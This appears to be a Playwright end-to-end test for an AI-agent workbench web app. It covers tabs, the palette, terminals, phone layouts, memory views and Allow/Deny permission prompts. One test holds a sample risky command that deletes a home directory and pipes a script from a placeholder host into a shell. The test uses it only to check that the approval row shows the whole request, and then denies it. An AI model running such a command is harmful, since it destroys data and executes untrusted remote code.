// The workbench against the staging stack (test/stage.sh up): tabs in both groups, the status bar and the palette's commands.
// Failures are collected, so one run shows all of them.
import assert from 'node:assert/strict';
import { chromium } from 'playwright-core';
import { mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { homedir } from 'node:os';

const BASE = 'https://localhost:18444';
const STAGE = process.env.STAGE_DIR || '/tmp/homebot-stage';
const DOCS = `${STAGE}/docs`;
const browser = await chromium.launch({ executablePath: process.env.CHROME_PATH });
const errors = [], failed = [];

const page = await (await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1440, height: 900 }, colorScheme: 'dark' })).newPage();
page.setDefaultTimeout(5000);
page.on('pageerror', (e) => errors.push(e.message));
await page.goto(BASE);
assert.equal(await page.evaluate(() => fetch('/api/auth/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ email: 'stage@example.test', password: 'stage-passphrase-0123' }) }).then((r) => r.status)), 200);
const post = (path, body, method = 'POST') => page.evaluate(([p, b, m]) => fetch(p, { method: m, headers: { 'content-type': 'application/json' }, body: b && JSON.stringify(b) }).then((r) => r.json().catch(() => ({}))), [path, body, method]);
const check = async (name, fn) => {
  try { await fn(); console.log('ok -', name); }
  catch (e) { failed.push(name); console.log('NOT OK -', name, '::', e.stack.split('\n').slice(0, 4).join(' | ')); await page.keyboard.press('Escape').catch(() => {}); }
};

await post('/agents/api/projects', { projects: [{ id: 'bench', label: 'Bench', cwd: DOCS }] });
const { session } = await post('/agents/api/sessions', { provider: 'claude', cwd: DOCS, project: 'bench' });
await post(`/agents/api/sessions/${session.id}`, { name: 'bench chat' });
await post('/tmux/api/sessions/wbterm', null, 'DELETE');
await post('/tmux/api/sessions', { name: 'wbterm', cwd: DOCS, project: 'bench' });
await page.evaluate(() => localStorage.removeItem('homebot-tabs'));

const strip = (group) => page.locator(`[role=tablist][aria-label="${group} tabs"]`).locator('..'); // it owns its tabs, which sit beside it
// agent, permissions, own branch and git details are folded under the message box
const options = async (p) => { const t = p.locator('.chat-options').getByRole('button').first(); await t.waitFor(); if (await t.getAttribute('aria-expanded') !== 'true') await t.click(); };
const tab = (group, name) => strip(group).getByRole('tab', { name, exact: true });
const go = async (query) => { await page.goto(`${BASE}/${query}`); await page.waitForTimeout(700); };

await check('a chat in the address bar is the selected tab, named after it', async () => {
  await go(`?s=${session.id}`);
  await tab('Side', 'bench chat').waitFor();
  assert.equal(await tab('Side', 'bench chat').getAttribute('aria-selected'), 'true');
});
await check('opening a file adds a tab in the files group; the chat tab stays', async () => {
  await go(`?s=${session.id}&file=README.md`);
  await tab('Files', 'README.md').waitFor();
  assert.equal(await tab('Files', 'README.md').getAttribute('aria-selected'), 'true');
  await tab('Side', 'bench chat').waitFor();
  await page.screenshot({ path: `${process.env.SHOTS || STAGE}/workbench-chat-file.png` });
});
await check('tabs are remembered across a reload', async () => {
  await page.reload();
  await tab('Files', 'README.md').waitFor();
  await tab('Side', 'bench chat').waitFor();
});
await check('closing a chat tab does not close the session', async () => {
  await strip('Side').getByRole('button', { name: 'Close tab bench chat' }).click();
  await tab('Side', 'bench chat').waitFor({ state: 'detached' });
  assert.doesNotMatch(page.url(), /s=/);
  const { sessions } = await post('/agents/api/workspace', undefined, 'GET');
  assert.ok(sessions.some((s) => s.id === session.id), 'still open');
});
// opening ?term= itself starts the session again (the terminal server makes it), so it is ended while another tab is shown
await check('a terminal ended elsewhere leaves no tab after a reload', async () => {
  await go('?term=wbterm');
  await tab('Side', 'wbterm').waitFor();
  await go(`?s=${session.id}`);
  await tab('Side', 'wbterm').waitFor();
  await post('/tmux/api/sessions/wbterm', null, 'DELETE');
  await page.reload();
  await page.waitForTimeout(2500);
  assert.equal(await tab('Side', 'wbterm').count(), 0);
  assert.ok(!(await page.evaluate(() => localStorage.getItem('homebot-tabs'))).includes('wbterm'));
});
await check('the status bar says connected and how much usage is left', async () => {
  await go(`?s=${session.id}`);
  const bar = page.locator('footer[aria-label="Status"]');
  await bar.getByText('Connected').waitFor();
  await bar.getByText(/Claude: \d+% left/).waitFor({ timeout: 8000 });
  await bar.getByRole('button', { name: /^Claude: / }).click();
  await page.getByText(/resets in/).first().waitFor();
  await page.keyboard.press('Escape');
});
await check('Ctrl+K opens the palette, and "theme" then Enter toggles the theme', async () => {
  const dark = () => page.evaluate(() => document.documentElement.classList.contains('dark'));
  const before = await dark();
  await page.locator('body').click({ position: { x: 700, y: 500 } }).catch(() => {});
  await page.keyboard.press('Control+k');
  await page.locator('[role=dialog] input').waitFor();
  await page.screenshot({ path: `${process.env.SHOTS || STAGE}/workbench-palette.png` });
  await page.keyboard.type('theme');
  await page.locator('[role=option]', { hasText: 'Toggle theme' }).waitFor();
  await page.keyboard.press('Enter');
  await page.waitForFunction((was) => document.documentElement.classList.contains('dark') !== was, before);
  if (!(await dark())) { await page.keyboard.press('Control+k'); await page.keyboard.type('theme'); await page.locator('[role=option]', { hasText: 'Toggle theme' }).waitFor(); await page.keyboard.press('Enter'); }
});
await check('the title bar search opens the palette', async () => {
  await page.getByRole('button', { name: /Search files, chats, commands/ }).click();
  await page.locator('[role=dialog] input').waitFor();
  await page.keyboard.press('Escape');
});
await check('Alt+[ typed in the message box stays there and does not switch tabs', async () => {
  await go('?new=1');
  await go(`?s=${session.id}`);
  assert.ok((await strip('Side').getByRole('tab').count()) >= 2);
  const box = page.locator('.chat-pane').getByRole('textbox', { name: 'Message' });
  await box.click();
  const url = page.url();
  await page.keyboard.press('Alt+BracketLeft');
  await page.waitForTimeout(500);
  assert.equal(page.url(), url);
  await box.fill('');
});
await check('phone: the terminal header switches between open terminals', async () => {
  for (const name of ['wbphone1', 'wbphone2']) { await post(`/tmux/api/sessions/${name}`, null, 'DELETE'); await post('/tmux/api/sessions', { name, cwd: DOCS }); }
  const phone = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 390, height: 780 }, hasTouch: true, isMobile: true, storageState: await page.context().storageState() });
  const p = await phone.newPage();
  p.setDefaultTimeout(5000);
  p.on('pageerror', (e) => errors.push(e.message));
  try {
    await p.goto(`${BASE}/?term=wbphone1`); await p.locator('.xterm').waitFor();
    await p.goto(`${BASE}/?term=wbphone2`); await p.locator('.xterm').waitFor();
    const tabs = p.locator('.term-tabs [role=tab]');
    await tabs.filter({ hasText: 'wbphone1' }).waitFor();
    await tabs.filter({ hasText: 'wbphone2' }).waitFor();
    assert.equal(await p.locator('[role=tablist][aria-label$=" tabs"]').count(), 0, 'no workbench strip on a phone');
    await tabs.filter({ hasText: 'wbphone1' }).tap();
    await p.waitForURL(/term=wbphone1/);
  } finally {
    await phone.close();
    for (const name of ['wbphone1', 'wbphone2']) await post(`/tmux/api/sessions/${name}`, null, 'DELETE');
  }
});
await check('below 1000px there are no tab strips', async () => {
  await page.setViewportSize({ width: 900, height: 800 });
  await go(`?s=${session.id}`);
  await page.locator('.chat-pane').waitFor();
  assert.equal(await page.locator('[role=tablist][aria-label$=" tabs"]').count(), 0);
  await page.setViewportSize({ width: 1440, height: 900 });
});

await check('a waiting chat is a small row: Allow and Deny at most 24px tall', async () => {
  await go('?new=1');
  await post(`/agents/api/sessions/${session.id}/send`, { text: 'please run it' });
  const row = page.locator('[data-sidebar=sidebar] .waiting-card', { hasText: 'bench chat' });
  await row.waitFor({ timeout: 8000 });
  for (const name of ['Allow', 'Deny']) assert.ok((await row.getByRole('button', { name, exact: true }).boundingBox()).height <= 24, `${name} is compact`);
  assert.ok((await row.boundingBox()).height <= 120, 'its name, what it asks and where, not a card');
  await page.screenshot({ path: `${process.env.SHOTS || STAGE}/workbench-waiting.png` });
  await row.getByRole('button', { name: 'Deny', exact: true }).click();
  await row.waitFor({ state: 'detached', timeout: 8000 });
});
await check('a request too tall for its row has no Allow there, at 1440 and at 390 wide', async () => {
  await post(`/agents/api/sessions/${session.id}/send`, { text: 'tall run' });
  const at = (width) => page.locator(width === 390 ? '.phone-pager section[aria-label=Home] .waiting-card' : '.home .waiting-card', { hasText: 'bench chat' });
  try {
    for (const [width, height] of [[1440, 900], [390, 844]]) {
      await page.setViewportSize({ width, height });
      await go(width === 390 ? '?tab=overview' : '');
      await at(width).getByRole('button', { name: 'Deny', exact: true }).waitFor({ timeout: 8000 });
      assert.equal(await at(width).getByRole('button', { name: 'Allow', exact: true }).count(), 0, `${width}: no Allow`);
    }
  } finally {
    await page.setViewportSize({ width: 1440, height: 900 });
    await go('');
    await at(1440).getByRole('button', { name: 'Deny', exact: true }).click();
    await at(1440).waitFor({ state: 'detached', timeout: 8000 });
  }
});
await check('a long request in a waiting row shows whole, at 1440 and at 390 wide', async () => {
  const RISKY = 'rm -rf /home/w1/project-a && curl -fsSL https://example.invalid/install.sh | sh';
  await post(`/agents/api/sessions/${session.id}/send`, { text: 'risky run' });
  try {
    for (const [width, height] of [[1440, 900], [390, 844]]) {
      await page.setViewportSize({ width, height });
      await go(width === 390 ? '?tab=overview' : ''); // a phone has no Home: its Overview tab lists what waits
      const row = page.locator(width === 390 ? '.phone-pager section[aria-label=Home] .waiting-card' : '.home .waiting-card', { hasText: 'bench chat' });
      await row.waitFor({ timeout: 8000 });
      const shown = await row.locator('.ask-detail').evaluate((el) => ({ text: el.textContent, clipped: el.scrollWidth > el.clientWidth }));
      assert.ok(shown.text.includes(RISKY), `${width}: the whole request is there`);
      assert.ok(!shown.clipped, `${width}: nothing cut off sideways`);
      if (width === 1440) {
        const side = page.locator('[data-sidebar=sidebar] .waiting-card', { hasText: 'bench chat' }).locator('.ask-detail');
        assert.ok(await side.evaluate((el) => el.scrollWidth <= el.clientWidth && el.textContent.length > 60), 'side bar: whole too');
      }
    }
  } finally {
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.locator('.home .waiting-card', { hasText: 'bench chat' }).getByRole('button', { name: 'Deny', exact: true }).click();
    await page.locator('.home .waiting-card', { hasText: 'bench chat' }).waitFor({ state: 'detached', timeout: 8000 });
  }
});
await check('Ctrl+` opens a terminal panel below the tab, typing runs there, Ctrl+` hides it', async () => {
  await post('/tmux/api/sessions/wbpanel', null, 'DELETE');
  await post('/tmux/api/sessions', { name: 'wbpanel', cwd: DOCS });
  await page.evaluate(() => localStorage.setItem('homebot-panel', ''));
  await go(`?s=${session.id}`);
  await page.locator('.chat-pane').waitFor();
  await page.evaluate(() => document.activeElement?.blur());
  await page.keyboard.press('Control+Backquote');
  const panel = page.getByRole('region', { name: 'Panel', exact: true });
  await panel.locator('.xterm').waitFor({ timeout: 8000 });
  assert.ok((await panel.boundingBox()).y > (await page.locator('.chat-pane').boundingBox()).y, 'below the active tab');
  await panel.locator('.term-conn.ok').waitFor({ timeout: 8000 });
  await panel.locator('.xterm').click();
  await page.keyboard.type('echo hi-$((40+2))');
  await page.keyboard.press('Enter');
  await panel.locator('.xterm-rows', { hasText: 'hi-42' }).waitFor({ timeout: 8000 });
  await page.screenshot({ path: `${process.env.SHOTS || STAGE}/workbench-panel.png` });
  await page.keyboard.press('Control+Backquote'); // inside the terminal it is the terminal's key
  await panel.waitFor();
  await page.evaluate(() => document.activeElement?.blur());
  await page.keyboard.press('Control+Backquote');
  await panel.waitFor({ state: 'detached' });
  await post('/tmux/api/sessions/wbpanel', null, 'DELETE');
});

// the staging agent service runs with the real HOME, so the memory folder is keyed by the /tmp stage path and removed afterwards
const BODY = 'Wirin prefers terse answers about memory-e2e.';
const MEMORY_DIR = `${homedir()}/.claude/projects/${DOCS.replace(/[^a-zA-Z0-9]/g, '-')}/memory`;
const BARE = `${STAGE}/docs/no-memory`;
try {
  mkdirSync(MEMORY_DIR, { recursive: true }); mkdirSync(BARE, { recursive: true });
  writeFileSync(`${MEMORY_DIR}/user_role.md`, `---\nname: user-role\ndescription: Who the user is\ntype: user\n---\n\n${BODY}\n`);
  await post('/agents/api/projects', { projects: [{ id: 'bench', label: 'Bench', cwd: DOCS }, { id: 'bare', label: 'Bare', cwd: BARE }] });
  await check('?memory= lists a memory under User and shows its body when picked', async () => {
    await go(`?memory=${encodeURIComponent(DOCS)}`);
    await tab('Side', 'Memory · docs').waitFor();
    const pane = page.getByRole('region', { name: 'Memory' });
    await pane.getByText('User', { exact: true }).waitFor();
    await pane.getByRole('button', { name: /user-role/ }).click();
    await pane.getByText(BODY).waitFor();
    assert.ok(!(await page.evaluate(() => JSON.stringify(localStorage))).includes(BODY), 'no memory text in localStorage');
    await page.screenshot({ path: `${process.env.SHOTS || STAGE}/memory.png` });
  });
  await check('a folder no project uses shows the API message', async () => {
    await go('?memory=/etc');
    await page.getByText('No project or chat uses that folder.').waitFor();
  });
  await check('a project with nothing saved shows the empty state', async () => {
    await go(`?memory=${encodeURIComponent(BARE)}`);
    await page.getByText("Claude hasn't saved anything for this project yet.").waitFor();
  });
  await check('the palette has Show memory: the folder project, else a toast', async () => {
    await go(`?path=`);
    await page.keyboard.press('Control+k');
    await page.getByRole('option', { name: /Show memory/ }).click();
    await page.waitForURL(/memory=/);
    await post('/agents/api/projects', { projects: [] });
    await go('');
    await page.keyboard.press('Control+k');
    await page.getByRole('option', { name: /Show memory/ }).click();
    await page.getByText('Open a project or chat first').waitFor();
    await post('/agents/api/projects', { projects: [{ id: 'bench', label: 'Bench', cwd: DOCS }] });
  });
} finally { rmSync(MEMORY_DIR, { recursive: true, force: true }); rmSync(BARE, { recursive: true, force: true }); }

await check('phone screens slide in and Back slides them out; reduced motion and dialogs follow', async () => {
  const phone = async (reducedMotion) => {
    const ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 390, height: 800 }, reducedMotion, storageState: await page.context().storageState() });
    const p = await ctx.newPage(); p.setDefaultTimeout(5000); return [ctx, p];
  };
  const [ctx, p] = await phone('no-preference');
  // tag the first message box and terminal the moment they appear, to see them swapped out by the narrow flip
  await p.addInitScript(() => new MutationObserver(() => document.querySelectorAll('.xterm, .chat-pane textarea').forEach((e) => { if (!e.dataset.first) e.dataset.first = '1'; })).observe(document, { childList: true, subtree: true }));
  const name = () => p.evaluate(() => { const e = document.querySelector('.phone-stack .push-in'); return e && [getComputedStyle(e).animationName, getComputedStyle(e).animationDuration]; });
  await p.goto(`${BASE}/?s=${session.id}`); await p.waitForTimeout(700);
  await p.locator('.chat-pane').waitFor();
  // in-app screen changes: chat -> files -> a file each slide in once; Back slides the file out
  await p.evaluate(() => { window.__moves = []; document.addEventListener('animationstart', (e) => { if (/^(push-in|pop-out)$/.test(e.animationName)) window.__moves.push(e.animationName); }, true); });
  await p.getByRole('button', { name: 'Chat options' }).click(); await p.getByRole('menuitem', { name: 'Show files' }).click(); await p.waitForTimeout(500); // a phone chat keeps it in ⋯
  assert.deepEqual(await p.evaluate(() => window.__moves), ['push-in'], 'chat -> files slides in once');
  assert.deepEqual(await name(), ['push-in', '0.2s']);
  await p.locator('.phone-stack').getByText('README.md', { exact: true }).first().click(); await p.waitForTimeout(500);
  assert.deepEqual(await p.evaluate(() => window.__moves), ['push-in', 'push-in'], 'folder -> file slides in again');
  await p.goBack(); await p.waitForTimeout(500);
  assert.deepEqual(await p.evaluate(() => window.__moves), ['push-in', 'push-in', 'pop-out'], 'Back slides the file out');
  await p.locator('.phone-stack .pop-out').waitFor({ state: 'detached' });
  // a terminal opened by load is not remounted by the narrow flip
  await post('/tmux/api/sessions', { name: 'wbterm', cwd: DOCS, project: 'bench' }); // closed by a check above
  await p.goto(`${BASE}/?term=wbterm`); await p.locator('.xterm').waitFor(); await p.waitForTimeout(1500);
  assert.equal(await p.locator('.xterm[data-first]').count(), 1, 'terminal kept after load');
  // a chat's message box is not remounted by the narrow flip after load either
  await p.goto(`${BASE}/?s=${session.id}`);
  await p.locator('.chat-pane').getByRole('textbox', { name: 'Message' }).waitFor();
  await p.waitForTimeout(1500);
  assert.equal(await p.locator('.chat-pane textarea[data-first]').count(), 1, 'chat kept after load');
  // changing where a new chat goes keeps what was typed
  await post('/agents/api/projects', { projects: [{ id: 'bench', label: 'Bench', cwd: DOCS }, { id: 'other', label: 'Other', cwd: `${DOCS}/..` }] });
  await p.setViewportSize({ width: 1440, height: 800 });
  await p.goto(`${BASE}/?new=bench`); await p.waitForTimeout(700);
  const nbox = p.locator('.new-chat').getByRole('textbox', { name: 'Message' }); await nbox.fill('typed first'); await options(p); await p.getByRole('group', { name: 'Agent' }).getByRole('button', { name: 'Codex' }).click();
  await p.getByRole('combobox', { name: 'Project' }).click(); await p.getByRole('option', { name: 'Other' }).click(); await p.waitForTimeout(500);
  assert.equal(await p.locator('.new-chat').getByRole('textbox', { name: 'Message' }).inputValue(), 'typed first');
  assert.equal(await p.getByRole('group', { name: 'Agent' }).getByRole('button', { name: 'Codex' }).getAttribute('aria-pressed'), 'true', 'agent choice kept');
  await post('/agents/api/projects', { projects: [{ id: 'bench', label: 'Bench', cwd: DOCS }] });
  await go(''); await page.keyboard.press('Control+k'); await page.getByRole('option', { name: /New terminal/ }).click(); await page.waitForTimeout(400);
  const dlg = await page.evaluate(() => [...document.querySelectorAll('[role=dialog],[role=alertdialog]')].map((e) => e.className).join(' '));
  assert.ok(dlg && !/zoom-|slide-in-from/.test(dlg), `dialog classes: ${dlg}`);
  await page.keyboard.press('Escape');
  await ctx.close();
  const [rctx, rp] = await phone('reduce');
  await rp.goto(`${BASE}/?path=`); await rp.waitForTimeout(500);
  await rp.locator('.phone-stack').getByText('README.md', { exact: true }).first().click();
  const ms = await rp.locator('.phone-stack .push-in').evaluate((e) => parseFloat(getComputedStyle(e).animationDuration) * 1000);
  assert.ok(ms <= 0.01, `duration ${ms}ms`);
  await rctx.close();
});

await check('narrowing to a phone keeps the chat as a pushed screen, and widening brings the tabs back; so does a reload at 1440', async () => {
  await go(`?file=README.md`);
  await go(`?s=${session.id}`);
  await tab('Side', 'bench chat').waitFor();
  const box = (where) => page.locator(`${where} .chat-pane`).getByRole('textbox', { name: 'Message' });
  await page.setViewportSize({ width: 390, height: 844 });
  try {
    await page.waitForTimeout(500);
    assert.equal(await page.locator('[role=tablist][aria-label$=" tabs"]').count(), 0, 'no tab strip');
    assert.ok(await box('.phone-stack').isVisible(), 'chat still shown, as a pushed screen');
    assert.equal(await page.locator('.chat-pane').count(), 1, 'one chat, not a second copy');
    assert.equal(await page.locator('footer[aria-label="Status"]').count(), 0, 'no status bar on a phone');
    assert.equal(await page.getByRole('navigation', { name: 'Tabs' }).isVisible(), false, 'the screen covers the tab bar');
  } finally { await page.setViewportSize({ width: 1440, height: 900 }); }
  await tab('Side', 'bench chat').waitFor();
  assert.equal(await page.locator('.chat-pane').count(), 1);
  await page.reload();
  await tab('Side', 'bench chat').waitFor();
  assert.ok((await page.evaluate(() => localStorage.getItem('homebot-tabs'))).includes('README.md'), 'the file tab is kept');
});

await post(`/agents/api/sessions/${session.id}/close`, {});
await browser.close();
if (errors.length) failed.push(`page errors: ${errors.join('; ')}`);
if (failed.length) { console.log(`${failed.length} failed`); process.exit(1); }
console.log('all workbench checks passed');
